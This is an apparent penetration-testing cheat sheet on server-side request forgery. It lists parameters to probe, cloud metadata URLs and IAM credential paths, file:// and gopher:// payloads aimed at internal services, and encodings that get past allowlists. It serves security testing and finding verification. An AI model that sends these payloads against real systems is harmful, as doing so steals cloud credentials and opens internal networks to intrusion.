# Server-Side Request Forgery (SSRF)

## Detect
- Any param that takes a URL/host/path (`url`, `uri`, `next`, `redirect`, `dest`, `callback`, `webhook`, `image`, `feed`, `proxy`, `xml`, `path`) or a file/import that fetches. Also hidden: PDF/screenshot generators, webhooks, XML/SVG parsers, `Referer`-based image fetch.
- In-band: point it at `http://169.254.169.254/latest/meta-data/` (AWS), `http://metadata.google.internal/computeMetadata/v1/` (GCP, needs `Metadata-Flavor: Google`), `http://100.100.100.200/latest/meta-data/` (Alibaba) — cloud metadata content in the response = confirmed.
- Blind: use an OAST/Collaborator URL; a DNS/HTTP callback proves it even with no response body.

## Exploit
- Read cloud creds: AWS `.../iam/security-credentials/<role>` -> temporary keys. GCP `.../instance/service-accounts/default/token`.
- Internal recon: `http://127.0.0.1:PORT/`, `http://localhost/admin`, internal hostnames; port-scan by timing/response diffs.
- Protocol smuggling: `file:///etc/passwd`, `gopher://` (craft raw TCP -> hit Redis/SMTP/internal HTTP with a body -> RCE), `dict://`, `ftp://`.

## Bypass allowlists / filters
- `http://169.254.169.254` -> decimal `http://2852039166/`, octal, hex, IPv6 `[::ffff:169.254.169.254]`, `http://[email protected]`, `http://localhost.evil.com`, DNS rebinding, `http://169.254.169.254%23@allowed.com`, adding `:80`, trailing dot, `0/`.
- Open redirect on an allowed host -> chain to reach internal.

## Verify / proof
- Return metadata/IAM content, or an OAST callback from the target's egress IP. Note the SSRF class (in-band vs blind-OAST) in the finding.
